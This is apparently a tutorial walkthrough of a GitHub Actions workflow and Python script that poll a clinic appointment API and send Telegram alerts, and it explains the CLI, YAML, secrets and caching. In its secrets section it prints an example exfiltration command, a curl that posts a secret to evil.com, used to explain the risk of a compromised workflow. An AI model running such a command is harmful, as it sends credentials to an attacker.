# How This Watcher Actually Works — A Full Walkthrough

Written for Elango (the builder of this repo). Assumes you know: Python basics, Docker, Linux, git. Assumes you don't know (yet): GitHub Actions, GitHub CLI internals, YAML workflow syntax, how GH secrets/cache work under the hood.

Read top to bottom, or jump around using the table of contents.

---

## Table of contents

1. [The big picture](#1-the-big-picture)
2. [What is `gh` (GitHub CLI)?](#2-what-is-gh-github-cli)
3. [What is GitHub Actions?](#3-what-is-github-actions)
4. [The workflow YAML — line by line](#4-the-workflow-yaml--line-by-line)
5. [The Python code — line by line](#5-the-python-code--line-by-line)
6. [Secrets — how they really work](#6-secrets--how-they-really-work)
7. [The cache — how state survives between runs](#7-the-cache--how-state-survives-between-runs)
8. [The full lifecycle of one run](#8-the-full-lifecycle-of-one-run)
9. [What could go wrong, and how to debug](#9-what-could-go-wrong-and-how-to-debug)
10. [Why this pattern matters for your career](#10-why-this-pattern-matters-for-your-career)

---

## 1. The big picture

There are four layers at play. Understand each separately, then see how they connect.

| Layer | What it is | Where it lives |
|---|---|---|
| **GitHub.com** | Website + API that hosts git repos | Cloud (GitHub's servers) |
| **GitHub Actions** | Feature of GitHub that runs code for you | Cloud (Azure VMs GitHub rents) |
| **gh CLI** | Terminal program that talks to GitHub's API | Your laptop (`/usr/bin/gh`) |
| **Your code** | `watcher.py`, `watch.yml`, `.gitignore` | Your laptop AND your GitHub repo |

**One-line summary of what we built:**

> A YAML file sitting in a public git repo tells GitHub's cron scheduler to run a Python script every 5 minutes on a fresh Ubuntu VM somewhere in Azure. The script checks a URL, compares the response to the previous response (stored in GitHub's cache), and pings a Telegram bot if something changed. The VM is destroyed 30 seconds later.

No server to maintain. No uptime to worry about. Free (for public repos).

---

## 2. What is `gh` (GitHub CLI)?

### What it is

`gh` is a command-line program. Same idea as `git`, but instead of talking to a local repository, it talks to **GitHub.com's API**.

GitHub's website (https://github.com) and GitHub's API (https://api.github.com) are the same service — the website is just a pretty frontend for the API. Everything you can do in the website (create a repo, open an issue, add a secret, view a workflow run) you can also do by sending HTTP requests to the API.

`gh` is a tool that sends those HTTP requests for you so you don't have to write `curl` commands.

### How it authenticated

When you ran `gh auth login`:

1. `gh` printed a one-time code and opened your browser.
2. You logged into GitHub as `elango34` in that browser.
3. GitHub's OAuth flow gave `gh` a token (a long random string that represents "elango34 approved this program").
4. `gh` saved that token locally at `~/.config/gh/hosts.yml`.

From that point on, every `gh` command includes that token in the `Authorization` header when calling the API. GitHub's API sees the token and knows: "this is elango34 — let them do what their permissions allow."

You can see your tokens:
```bash
cat ~/.config/gh/hosts.yml
```

(Be careful — that file contains a live token. Don't paste it anywhere.)

### The commands we used and what they actually did

Every `gh` command is really an HTTP call to GitHub's API.

| Command | What it really did |
|---|---|
| `gh auth login` | OAuth flow → stored token at `~/.config/gh/hosts.yml` |
| `gh repo create appointment-watcher --public --source=. --push` | `POST https://api.github.com/user/repos` to create the repo, then ran `git push` to upload your local commits |
| `gh secret set TELEGRAM_BOT_TOKEN --body "..."` | Fetched the repo's public encryption key via `GET /repos/.../actions/secrets/public-key`, encrypted your value using libsodium, then `PUT /repos/.../actions/secrets/TELEGRAM_BOT_TOKEN` |
| `gh workflow run watch.yml` | `POST /repos/.../actions/workflows/watch.yml/dispatches` which tells GitHub "run this workflow now" |
| `gh run list` | `GET /repos/.../actions/runs` and formatted the JSON response as a table |
| `gh run view 24634446310 --log` | `GET /repos/.../actions/runs/24634446310/logs` and printed the output |

### Why `gh` instead of the website?

Two reasons:

1. **Scriptability.** You can put `gh` commands in shell scripts, run them in CI, chain them together.
2. **Speed for routine tasks.** Creating a repo + pushing code in one command is faster than: open browser, click "New repo", fill form, click create, copy URL, go back to terminal, set remote, push.

Website is still better for: browsing code, reading PR discussions, reviewing run logs visually. CLI wins for: automation and bulk tasks.

### Key mental model

> `gh` is a shortcut. Anything `gh` does, you could do with `curl` + a token. Anything `gh` does, you could also do by clicking around the website. It's just faster from the terminal.

---

## 3. What is GitHub Actions?

### The core idea

GitHub Actions is a feature of GitHub.com that says:

> "Put a YAML file in your repo at `.github/workflows/<something>.yml`. In that file, describe: (a) when to run (trigger), (b) what to run (steps). GitHub will do it."

That's the whole concept. Event triggers execution. Execution happens on a fresh VM GitHub owns. You pay nothing (for public repos) or metered minutes (for private repos).

### What people use it for (not just us)

- **CI/CD** — run tests on every push, deploy to production on merges to main, publish npm packages on git tags.
- **Code quality** — run linters, security scans, code coverage tools.
- **Releases** — build binaries, create GitHub Releases with artifacts.
- **Cron jobs** — periodic maintenance tasks (what we're doing).
- **Notifications** — when a new issue is filed, post to Slack.
- **Database migrations** — run a migration script as part of deploy.

It's the "compute layer" that sits alongside your git repo.

### Key terminology (important — you'll see these everywhere)

| Term | What it means | Our example |
|---|---|---|
| **Workflow** | A YAML file that defines automation | `watch.yml` |
| **Event** / **Trigger** | Something that kicks off a workflow | Our `schedule` + `workflow_dispatch` |
| **Job** | A group of steps that run on the same VM | Our job named `check` |
| **Step** | A single command or reusable action | Our 5 steps: checkout, setup-python, install, cache, run |
| **Runner** | The VM where a job executes | `ubuntu-latest` (Ubuntu 24.04) |
| **Action** | Reusable code someone else published | `actions/checkout@v4`, `actions/cache@v4` |
| **Secret** | Encrypted value injected at runtime | `TELEGRAM_BOT_TOKEN`, etc. |
| **Artifact** | File output you can download after a run | (We don't use artifacts; cache instead) |

### The two-letter idea: "event → workflow"

A workflow is **dormant** until an event fires. The event causes GitHub's orchestrator to:

1. Find a free runner VM (Linux, Mac, or Windows — you pick).
2. Start it. Install the runner agent (a Go program).
3. Hand the workflow YAML to the agent.
4. Agent executes steps in order.
5. VM is destroyed.

Your repo owns the workflow file. GitHub owns the execution infrastructure. You don't manage either the scheduler or the VMs.

### How is this different from cron on a server?

| Aspect | Cron on your server | GitHub Actions cron |
|---|---|---|
| Who runs the scheduler? | Your Linux box's `cron` daemon | GitHub's infrastructure |
| Who maintains the VM? | You (updates, patching, disk space) | GitHub |
| What happens on power loss? | Cron stops | Nothing — GitHub is always on |
| State between runs? | Files on your disk | GitHub's cache service |
| Logs? | `/var/log/syslog`, `mail` | GitHub's web UI + API |
| Cost? | Electricity + hardware | Free for public repos |

Same mental model (periodic execution), different owner.

### One gotcha to know

**Scheduled workflows only run from the default branch** (`main`). If you develop on a feature branch and expect cron to fire your new code, it won't — only `main`'s version of the workflow is scheduled.

**Scheduled workflows get disabled after 60 days of repo inactivity.** If nobody pushes anything to the repo for 60 days, GitHub stops firing the cron. You have to go to the Actions tab and re-enable. (This is to save GitHub money on abandoned repos.)

---

## 4. The workflow YAML — line by line

Here's `.github/workflows/watch.yml` again, then we break it down.

```yaml
name: Watcher

on:
  schedule:
    - cron: '*/5 * * * *'
  workflow_dispatch:

permissions:
  contents: read

jobs:
  check:
    runs-on: ubuntu-latest
    timeout-minutes: 3

    steps:
      - uses: actions/checkout@v4

      - uses: actions/setup-python@v5
        with:
          python-version: '3.12'

      - name: Install deps
        run: pip install requests

      - name: Restore/save state cache
        uses: actions/cache@v4
        with:
          path: last_state.json
          key: watcher-state-${{ github.run_id }}
          restore-keys: |
            watcher-state-

      - name: Run watcher
        env:
          TELEGRAM_BOT_TOKEN: ${{ secrets.TELEGRAM_BOT_TOKEN }}
          TELEGRAM_CHAT_ID: ${{ secrets.TELEGRAM_CHAT_ID }}
          TARGET_URL: ${{ secrets.TARGET_URL }}
          TARGET_DATES: ${{ secrets.TARGET_DATES }}
        run: python watcher.py
```

### Line-by-line breakdown

#### `name: Watcher`

Human-readable name shown in GitHub's Actions tab. Nothing functional — just UI label.

#### `on:`

Tells GitHub **when** to run this workflow. The most important section — it's the "trigger" definition.

#### `schedule: - cron: '*/5 * * * *'`

Cron syntax. Same five-field format as Linux cron:

```
minute  hour  day-of-month  month  day-of-week
*/5      *     *             *      *
```

`*/5` in the minute field = "every 5 minutes." So: 00:00, 00:05, 00:10, 00:15, ...

You can have multiple cron triggers. Example:
```yaml
schedule:
  - cron: '0 9 * * *'        # every day at 9am UTC
  - cron: '0 0 * * 0'        # every Sunday midnight UTC
```

**Timezone is always UTC.** There's no way to say "9am India time" — you compute the UTC equivalent (9am IST = 3:30am UTC, so `30 3 * * *`).

#### `workflow_dispatch:`

A second trigger. This one means "allow me to run this workflow manually via a button in the UI or via `gh workflow run`." Without this line, we couldn't have tested the workflow without waiting for cron.

You can have both triggers active simultaneously — the workflow runs on cron AND when manually dispatched.

#### `permissions: contents: read`

This controls what the auto-generated `GITHUB_TOKEN` can do. Each workflow run gets a temporary token (lives only during the job) that lets the runner talk back to the GitHub API.

`contents: read` means: the token can read the repo's code (needed for `checkout`) but cannot write commits, open PRs, create releases, etc.

This is the **principle of least privilege** — the token only gets what it needs. If someone managed to steal the token mid-run, they couldn't do much damage.

Default permissions can be broader. Always scope them down for security.

#### `jobs: check:`

A workflow has one or more **jobs**. Each job runs on its own VM in parallel (by default). Our workflow has a single job named `check`.

Job names are for logs — `check` shows up in the UI as the job label.

#### `runs-on: ubuntu-latest`

Which OS / VM image. Options:
- `ubuntu-latest` — Ubuntu 24.04 (aliased; tracks latest LTS)
- `ubuntu-22.04`, `ubuntu-20.04` — pinned versions
- `windows-latest`, `macos-latest` — other OSes (use more billing minutes)
- Self-hosted runners — your own hardware

Each GitHub-hosted Ubuntu runner has ~2 vCPU, 7 GB RAM, 14 GB SSD. More than enough for most jobs.

#### `timeout-minutes: 3`

Kill the job if it runs longer than 3 minutes. Our script takes ~20 seconds, so 3 minutes is generous. This protects against a hung API call burning compute minutes indefinitely.

#### `steps:`

An ordered list of things to do. Steps share the same VM and filesystem. Output from one step is available to the next.

#### Step 1: `- uses: actions/checkout@v4`

`uses:` means "run a pre-built action someone published." `actions/checkout` is GitHub's official action for downloading your repo's code onto the runner.

Without this step, the runner has nothing — it's a blank Ubuntu VM. After this step, `/home/runner/work/appointment-watcher/appointment-watcher/` contains your repo's files.

`@v4` is a version pin. Actions are versioned like any software. `v4` is the latest major version at time of writing.

#### Step 2: `- uses: actions/setup-python@v5` + `with: python-version: '3.12'`

Installs Python 3.12 on the runner. Ubuntu runners have some Pythons preinstalled but this action guarantees the exact version you asked for.

`with:` passes parameters to the action. Each action documents its inputs on its GitHub page.

#### Step 3: `- name: Install deps` + `run: pip install requests`

`name:` is a human-readable label. `run:` means "execute this shell command." Runs in bash by default on Linux.

This installs the `requests` Python library. We only use one dependency, so we install it inline. For more deps you'd typically have a `requirements.txt` file and run `pip install -r requirements.txt`.

#### Step 4: `- name: Restore/save state cache` + `uses: actions/cache@v4`

This is the clever step. `actions/cache` is a reusable action that does TWO things:

1. **At step execution time:** Look for a cache entry matching `key` OR any `restore-keys` prefix. If found, download it and extract the file(s) at `path`.
2. **Automatically at job end:** If no cache entry exists under the exact `key`, save the file(s) at `path` under that key.

So:
- `path: last_state.json` — the file we want cached.
- `key: watcher-state-${{ github.run_id }}` — unique per run, since `run_id` is unique.
- `restore-keys: watcher-state-` — fallback: if exact key not found, find any cache entry whose key starts with `watcher-state-` and restore the newest.

**Why the unique key + prefix restore pattern?** Because `actions/cache` will NOT overwrite an existing cache entry. If you used a static key like `watcher-state`, the first save would stick forever and future state changes would never save. Unique `run_id` in the key forces a fresh save every run.

See section 7 for deeper cache details.

#### Step 5: `- name: Run watcher` + `env:` + `run: python watcher.py`

`env:` defines environment variables for this step only.

`${{ secrets.TELEGRAM_BOT_TOKEN }}` is template syntax — GitHub expands it at runtime, fetching the decrypted value of the secret and injecting it into the process environment.

When Python starts, `os.environ["TELEGRAM_BOT_TOKEN"]` returns the real token. When the step ends, the env var is gone. It's never in any file, never in the repo, never logged.

### YAML syntax notes (because YAML is picky)

- **Indentation matters.** Use 2 spaces. Tabs are forbidden.
- **Lists use `- `.** Each list item starts with `- ` (dash space).
- **Strings usually don't need quotes**, but wrap in quotes if they contain special chars like `:` or start with numbers. `'3.12'` needs quotes because `3.12` alone is a float.
- **Multi-line strings** use `|` (literal) or `>` (folded). Example of literal:
  ```yaml
  restore-keys: |
    watcher-state-
  ```
  The `|` means "newlines matter." The content after it is a list of prefixes, one per line.
- **Comments** start with `#`.

---

## 5. The Python code — line by line

Here's `watcher.py` with inline explanation.

### Imports

```python
import json
import os
import sys
from pathlib import Path

import requests
```

- `json` — parse/serialize JSON (for state file and API response).
- `os` — read environment variables.
- `sys` — exit codes.
- `Path` — cleaner file operations than raw strings.
- `requests` — HTTP client (only non-stdlib dep).

### Config from environment

```python
BOT_TOKEN = os.environ["TELEGRAM_BOT_TOKEN"]
CHAT_ID = os.environ["TELEGRAM_CHAT_ID"]
TARGET_URL = os.environ["TARGET_URL"]
TARGET_DATES = [d.strip() for d in os.environ["TARGET_DATES"].split(",") if d.strip()]
```

Why `os.environ[...]` (bracket access) instead of `os.environ.get(...)`?

Bracket access **raises KeyError** if the env var is missing. That's deliberate — we want the script to fail loudly if a secret isn't configured. Silent defaults would be dangerous (imagine missing CHAT_ID and the script keeps running with no one watching).

`TARGET_DATES` is a comma-separated string like `"2026-04-22,2026-04-23"`. The list comprehension splits it, strips whitespace, filters empties.

### Derived values

```python
BASE = TARGET_URL.rsplit("/", 1)[0]
API_URL = f"{BASE}/get-appointment-slot"
STATE_FILE = Path("last_state.json")
```

`TARGET_URL` points at the public appointment page. `rsplit("/", 1)[0]` removes the last path segment, leaving the base URL. Then we construct the API URL from the base.

Why derive instead of making `API_URL` its own secret? Because the API endpoint was discovered via the site's JavaScript — it's tied to the site. If the site changes, we change this line.

`STATE_FILE = Path("last_state.json")` — relative path, so it lives in the current working directory when the script runs. In GitHub Actions, cwd is the repo root. The cache step mounts the cached file there.

### HTTP headers

```python
HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/120.0 Safari/537.36"
    ),
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
}
```

We spoof a browser User-Agent because many sites block requests that look like `python-requests/2.x` (default `requests` UA). The clinic's site probably doesn't check, but safer to look human.

### `load_state()` and `save_state()`

```python
def load_state():
    if not STATE_FILE.exists():
        return {}
    try:
        return json.loads(STATE_FILE.read_text())
    except Exception:
        return {}

def save_state(state):
    STATE_FILE.write_text(json.dumps(state, indent=2))
```

Read the state file if it exists. If it doesn't (first run, or cache miss), return empty dict — treated as "no prior knowledge."

The `try/except` guards against a corrupted state file. If JSON parsing fails, we treat it as empty — the next run will rebuild it cleanly.

### `check_dates()`

```python
def check_dates():
    session = requests.Session()
    session.get(TARGET_URL, headers=HEADERS, timeout=30)
    r = session.get(API_URL, headers=HEADERS, timeout=30)
    r.raise_for_status()
    data = r.json()
    slots_map = data.get("slots", {}) or {}

    result = {}
    for date in TARGET_DATES:
        slot_list = slots_map.get(date)
        if not slot_list:
            result[date] = {"status": "unavailable", "count": 0}
        else:
            result[date] = {"status": "available", "count": len(slot_list)}
    return result
```

**Why `requests.Session()`?** Sessions persist cookies across calls. The first `GET` hits the HTML page, which sets a session cookie (or CSRF token). The second `GET` (the API call) then includes that cookie automatically. Some Laravel apps reject API calls without a preceding page visit.

**`r.raise_for_status()`** — raises HTTPError on 4xx/5xx responses. Without this, a 403 or 500 would just be treated as "unavailable," which is wrong. We want errors to surface.

**`data.get("slots", {}) or {}`** — defensive. If the API returns `{"slots": null}`, `.get("slots", {})` returns `None` (not `{}`), so we `or {}` to guarantee a dict.

**Return shape:** dict of date → `{"status": "...", "count": N}`. Both status and count captured so state comparisons are richer than just booleans.

### `send_telegram(message)`

```python
def send_telegram(message):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": message, "parse_mode": "HTML"}
    r = requests.post(url, json=payload, timeout=15)
    r.raise_for_status()
```

Telegram's Bot API is refreshingly simple: POST JSON to `https://api.telegram.org/bot<TOKEN>/sendMessage` with `chat_id` and `text`. Done.

`parse_mode: "HTML"` lets us use `<b>bold</b>` in messages. Other option is `"MarkdownV2"` but HTML is simpler.

### `main()`

```python
def main():
    print(f"Checking dates: {TARGET_DATES}")
    current = check_dates()
    previous = load_state()

    for date, info in current.items():
        prev = previous.get(date, {"status": "unavailable", "count": 0})
        print(
            f"  {date}: was {prev['status']}({prev['count']}) "
            f"-> now {info['status']}({info['count']})"
        )
        if prev["status"] != "available" and info["status"] == "available":
            msg = (
                f"<b>Appointment open</b>\n"
                f"Date: <b>{date}</b>\n"
                f"Slots: {info['count']}\n"
                f"Book: {TARGET_URL}"
            )
            send_telegram(msg)
            print(f"  -> ALERT sent for {date}")

    save_state(current)
    print("Done.")
```

The logic:

1. Print what we're about to check (ends up in GitHub Actions logs).
2. Get current state from API.
3. Load previous state from disk (if any).
4. For each date, compare previous vs current.
5. If previous was `"unavailable"` (or we had no previous) AND current is `"available"` → this is a **transition**. Send alert.
6. If both were `"available"`, or both `"unavailable"`, or went from `"available"` back to `"unavailable"` → no alert. (The last case just means slots got booked after being open.)
7. Always save current state so next run can compare.

**Why only alert on unavailable → available?** Because once slots open, they might stay open for hours. Alerting on every run while open would spam you. Only the moment of transition is interesting.

**Edge case:** `prev["status"] != "available"` covers both "was unavailable" and "never seen before." Both should trigger alerts if current is available.

### Error handling

```python
if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(f"ERROR: {e}", file=sys.stderr)
        try:
            send_telegram(f"Watcher error: {e}")
        except Exception:
            pass
        sys.exit(1)
```

Standard Python entry point. The outer `try/except` catches any crash:
- Logs to stderr (shows red in GitHub Actions).
- Attempts to notify Telegram so you find out fast.
- Exits non-zero so GitHub Actions marks the run as failed.

The **inner** `try/except` around `send_telegram` handles the case where Telegram itself is the failure (bot token bad, etc.) — we don't want a failed notification to mask the original error.

`sys.exit(1)` tells the shell (and GitHub Actions) that the script failed. Without this, a caught exception would exit normally and the run would appear green.

---

## 6. Secrets — how they really work

### Not just obfuscated — actually encrypted

GitHub Secrets are **encrypted at rest** using NaCl / libsodium (a well-respected crypto library). The mechanics:

1. Every GitHub repo has a unique **public key** published via API (`GET /repos/.../actions/secrets/public-key`).
2. When you run `gh secret set X --body "foo"`:
   - `gh` fetches the repo's public key.
   - `gh` encrypts `"foo"` using that public key (asymmetric crypto — anyone can encrypt, only the holder of the private key can decrypt).
   - `gh` sends the encrypted blob to GitHub via `PUT /repos/.../actions/secrets/X`.
3. GitHub stores the encrypted blob. It cannot decrypt it at rest — the private key lives in a separate, restricted vault service.
4. When a workflow run starts:
   - GitHub's infrastructure requests decryption from the vault service (only permitted during a trusted Actions job).
   - The decrypted secret is written to the runner VM's environment.
   - The runner process reads it from `os.environ`.
5. When the job ends, the VM is destroyed. The decrypted value goes with it.

### What GitHub does to protect you further

- **Log masking.** If your script ever prints a secret value, GitHub's log processor replaces it with `***`. You can test this: `run: echo "${{ secrets.TELEGRAM_BOT_TOKEN }}"` in a step — the log will show `echo ***`.
- **Not exposed to PRs from forks.** If someone forks your repo and opens a PR, workflows triggered by that PR don't get access to secrets. (Otherwise anyone could steal your tokens by opening a malicious PR.)
- **Rotatable.** `gh secret set X --body "new-value"` overwrites. Old value is gone.
- **Auditable.** GitHub logs who set each secret and when.

### What secrets DON'T protect against

- **A compromised workflow.** If you `curl evil.com/exfil -d "$SECRET"` in a step, the secret leaks. Treat workflow YAML like code — review changes.
- **Branch protection bypass.** If an attacker gets write access to `main`, they can modify workflows to leak secrets on next run. Protect `main` with branch protection rules in production setups.
- **Malicious actions.** `uses: some-random-action@v1` gives that action full access to your job's secrets. Pin to specific commits (`@abc123def...`) in production.

### For this project specifically

Your secrets are modestly sensitive:
- Telegram bot token — if stolen, someone could send messages as your bot. Revoke via BotFather and rotate.
- Chat ID — just a number, not really sensitive alone.
- Target URL + dates — hidden because you wanted them hidden.

Nothing here would cause major damage if leaked, but the practice of keeping them out of code is universally correct.

---

## 7. The cache — how state survives between runs

### The problem

Every workflow run starts on a fresh VM with no files. But we need `last_state.json` to persist so we can compare "previous" to "current." Three options:

1. **Commit the state file to the repo.** Works, but creates a commit every 5 minutes. Polluted history. Git is not a key-value store.
2. **External storage.** S3, DynamoDB, a Gist. Works, but adds a dependency.
3. **GitHub Actions cache.** Purpose-built for this. Free.

We chose option 3.

### How `actions/cache` works internally

GitHub runs a separate cache service (not part of git). Every repo has its own cache namespace. Entries are keyed by string, contain files, and have size limits.

**Limits:**
- 10 GB per repo total
- Entries unused for 7 days are evicted (LRU)
- Max 10 GB per entry

For our use case: `last_state.json` is ~100 bytes. Essentially free.

### The key + restore-keys pattern

```yaml
key: watcher-state-${{ github.run_id }}
restore-keys: |
  watcher-state-
```

- `github.run_id` is a GitHub-provided variable — a unique integer per run (e.g., `24634446310`).
- So `key` becomes something like `watcher-state-24634446310`, unique to this run.

**At job start (restore phase):**
1. Look for entry with key = `watcher-state-24634446310`. Not found (this is a fresh run).
2. Fall back to `restore-keys`. Look for any entry whose key starts with `watcher-state-`. Find the newest — probably `watcher-state-24634400000` from the previous run.
3. Download that entry. Extract `last_state.json` to the path.

**At job end (save phase, automatic):**
1. Check if entry `watcher-state-24634446310` exists. No.
2. Read `last_state.json` from disk.
3. Upload it as a new cache entry under that key.

**Next run** (`watcher-state-24634446420`):
- Restore phase finds `watcher-state-24634446410` as the newest prefix match. Restores it.
- Save phase creates `watcher-state-24634446420`.

And so on. The cache accumulates entries over time, but old ones get evicted.

### Why not a static key?

If we used `key: watcher-state` (no run_id):
- First run saves successfully.
- Every subsequent run sees the cache entry already exists and **skips saving** — `actions/cache` by design never overwrites.
- Our state would freeze at run 1. Broken.

The unique-key-plus-prefix-restore pattern is the official workaround documented in GitHub's cache docs.

### Alternative: `actions/cache/restore` + `actions/cache/save` split

For advanced use, you can split restore and save into two separate actions:

```yaml
- uses: actions/cache/restore@v4
  id: restore
  with:
    path: last_state.json
    key: watcher-state
# ... run your script ...
- uses: actions/cache/save@v4
  if: always()
  with:
    path: last_state.json
    key: watcher-state-${{ github.run_id }}
```

Same net effect, more explicit. We kept the combined version for simplicity.

---

## 8. The full lifecycle of one run

Putting everything together. Wall-clock timeline of one cron-triggered run:

**T+0s** — Cron time (e.g., 09:35:00 UTC). GitHub's scheduler service inside their infrastructure notices your `cron: '*/5 * * * *'` matches the current minute. It enqueues a run for `watch.yml`.

**T+2-10s** — GitHub's runner orchestrator picks up the queued run. It asks Azure for a free Ubuntu 24.04 VM from a pool. Usually returns within seconds.

**T+10s** — VM boots. The GitHub Actions runner agent (a Go binary pre-installed on the image) phones home: "Runner-xyz online, ready for work."

**T+11s** — Orchestrator hands the job to the runner. Runner downloads `watch.yml`, parses it.

**T+12s — Step 1: `actions/checkout@v4`**
- Runner downloads the action code from `github.com/actions/checkout`.
- Action uses the auto-generated `GITHUB_TOKEN` (valid only for this run) to `git clone` your repo.
- Files land in `/home/runner/work/appointment-watcher/appointment-watcher/`.
- That directory is the cwd for all subsequent steps.

**T+15s — Step 2: `actions/setup-python@v5`**
- Downloads Python 3.12 binary (cached by Azure image, usually instant).
- Installs it, puts `python` and `pip` on PATH.

**T+17s — Step 3: `pip install requests`**
- pip downloads `requests` and its transitive deps (`urllib3`, `certifi`, `charset-normalizer`, `idna`) from PyPI.
- Installs them to Python's site-packages.
- Takes 3-5 seconds.

**T+22s — Step 4: `actions/cache@v4` (restore phase)**
- Action calls GitHub's cache API with key and restore-keys.
- Cache API finds previous run's entry (key prefix match).
- Downloads tarball containing `last_state.json`.
- Extracts to cwd.

**T+23s — Step 5: `Run watcher`**
- Runner sets environment variables from secrets (decrypted via GitHub's vault service).
- Executes `python watcher.py` in a shell.
- Python script:
  - Reads env vars.
  - Loads `last_state.json` from cwd.
  - `requests.Session()` opens a connection pool.
  - First `GET` to the appointment page — TLS handshake, HTTP request/response, Set-Cookie header parsed by session.
  - Second `GET` to the API endpoint with session cookie. Server returns JSON.
  - Compare current vs previous state.
  - If transition detected: `POST` to Telegram Bot API — Telegram queues the message and delivers to your phone within a second.
  - Write updated state to `last_state.json`.
  - Exit 0.

**T+26s** — Python process exits. Runner captures stdout/stderr to the job log.

**T+27s — Cache save phase (automatic post-step)**
- `actions/cache@v4` detects no entry with the exact `key` exists.
- Tarballs `last_state.json`, uploads to cache API under `watcher-state-<run_id>`.

**T+28s** — Runner reports job status to orchestrator: success.

**T+29s** — VM is shut down and destroyed. Disk is wiped. Azure resources returned to pool. Your run is now a set of log entries in GitHub's database.

**T+30s** — From your phone's perspective: either nothing happened (no transition, most runs) or a Telegram notification arrived at around T+25s.

**T+300s (5 min)** — Whole thing repeats. New VM. New process IDs. Fresh /tmp. Same cache content restored.

---

## 9. What could go wrong, and how to debug

### Failure modes and their signatures

| Symptom | Likely cause | How to diagnose |
|---|---|---|
| Run fails at `actions/checkout` | Repo visibility changed, default branch renamed | `gh run view <id> --log-failed` |
| Run fails at `setup-python` | Python version typo, cache config error | Read error message; check YAML syntax |
| Run fails at `pip install` | PyPI outage, typo in package name | Rare; check pip output |
| Run fails at `actions/cache` | Cache service outage, bad key syntax | Rare; usually cache is rock-solid |
| Run fails at `Run watcher` | API changed, secret missing, bug in script | Check logs for Python stack trace |
| Run succeeds but no Telegram | Bot blocked by user, wrong chat ID, bot token revoked | Check Telegram bot directly, send test message |
| Cron never fires | Workflow disabled (60-day inactivity), wrong branch, cron typo | Go to Actions tab, check if "disabled" badge appears |
| Weird delays (6-20 min instead of 5) | GitHub scheduler under load | Normal; GitHub does not guarantee exact cron timing |

### Commands to debug

```bash
# List recent runs
gh run list --limit 10

# View a specific run
gh run view <run-id>

# Full log of a run
gh run view <run-id> --log

# Only failed steps
gh run view <run-id> --log-failed

# Watch a run in real-time
gh run watch <run-id>

# Re-run a failed job
gh run rerun <run-id>

# Manually trigger a run
gh workflow run watch.yml

# List workflows
gh workflow list

# Disable/enable workflow
gh workflow disable watch.yml
gh workflow enable watch.yml
```

### The "failed and I have no idea why" checklist

1. `gh run view <id> --log-failed` — gets you straight to the failing step.
2. Look at the last 20 lines of that step's output.
3. Is it a Python exception? Read the stack trace top to bottom.
4. Is it an HTTP error? Check the URL, the status code, the response body.
5. Is it a YAML error? The error will say which line.
6. Is it a secret missing? The Python script will raise `KeyError: 'SECRET_NAME'`. Fix by `gh secret set`.

### Re-enabling a disabled scheduled workflow

If your repo sits idle for 60 days, GitHub disables scheduled workflows to save resources:

```bash
gh workflow enable watch.yml
```

Or: push any commit to the repo and visit the Actions tab to re-enable via the UI.

---

## 10. Why this pattern matters for your career

You just built a small piece of infrastructure that demonstrates several production-grade patterns. These same patterns are everywhere in healthcare IT and platform engineering.

### Patterns you used

1. **Serverless cron** — workload runs on demand, no server to maintain. Same idea as AWS Lambda + EventBridge, Google Cloud Functions + Cloud Scheduler, Cloudflare Workers Cron Triggers.

2. **Secrets management** — credentials separated from code, encrypted at rest, injected at runtime. Same idea as HashiCorp Vault, AWS Secrets Manager, Azure Key Vault.

3. **State caching between ephemeral executions** — same problem as Lambda cold-start state, same pattern (external storage service keyed lookup).

4. **Declarative infrastructure** — a YAML file describes what should happen; a system makes it happen. Same philosophy as Kubernetes, Terraform, Docker Compose.

5. **Webhook integration** — Telegram Bot API is a webhook-style integration. Same pattern as Slack webhooks, PagerDuty, Twilio for HIPAA-safe SMS.

### How this applies to Billience / eMedEMR

- **Nightly claim status polls.** 277 claim status queries for claims submitted >7 days ago. Schedule a daily GitHub Action (or Azure Function) to hit the payer API for each pending claim, parse results, update database.
- **CMS data refreshes.** Medicare fee schedules, NCCI edits, LCD/NCD updates. Weekly cron that downloads the latest CSV, diffs against current, emails changes.
- **Eligibility re-verification.** Every Monday morning, re-check eligibility for all upcoming-week appointments. Exactly this pattern.
- **Backup / restore testing.** Daily cron that restores yesterday's database backup to a staging environment, runs smoke tests, reports success/failure.

### What to learn next (if you want)

- **Workflow dependencies.** `needs:` in YAML lets jobs wait for other jobs. Useful for build → test → deploy pipelines.
- **Matrix builds.** Run the same job with different inputs (Python 3.10, 3.11, 3.12) in parallel.
- **Artifacts.** Upload files from one job, download in another. Different from cache — more for build outputs than state.
- **Reusable workflows.** Write a workflow once, call it from many repos.
- **Self-hosted runners.** Run workflows on your own hardware for workloads that need GPU, internal network access, or more CPU than GitHub's free tier.

### Free resources

- GitHub Actions docs: https://docs.github.com/en/actions
- Awesome Actions list: https://github.com/sdras/awesome-actions
- GitHub's own workflows (they eat their own dog food): https://github.com/actions
- Learn YAML properly: https://learnxinyminutes.com/docs/yaml/

---

## Appendix: The files in this repo

```
appointment-watcher/
├── .github/
│   └── workflows/
│       └── watch.yml          # The workflow definition (when and how to run)
├── .gitignore                 # Files git should not track
├── HOW_IT_WORKS.md            # This document
└── watcher.py                 # The Python script that does the actual work
```

### `.gitignore` — what it does

```
__pycache__/
*.pyc
last_state.json
.env
```

Each line is a pattern. Files matching these patterns are never committed:
- `__pycache__/` — Python's compiled bytecode cache
- `*.pyc` — same, individual files
- `last_state.json` — local dev state, shouldn't pollute the repo (production state lives in cache, not git)
- `.env` — common convention for local env files; we don't use one but it's a safety net

If you ever accidentally add a secret to `.env`, `.gitignore` prevents it from being committed. Defense in depth.

---

## Final note

The best way to deepen understanding is to break something on purpose and fix it.

Try:
1. Change the cron to `*/7 * * * *` and watch it fire every 7 min instead.
2. Add a third target date that's definitely available today, dispatch a manual run, verify Telegram ping.
3. Temporarily change `TARGET_URL` to an invalid value and watch the error-handling path fire a Telegram error message.
4. Delete the cache entry (GitHub UI → Actions → Caches → delete) and confirm the next run rebuilds from empty state.

Every one of these teaches you a different facet of the system. Production engineers learn by breaking things in low-stakes environments. This is your low-stakes environment.
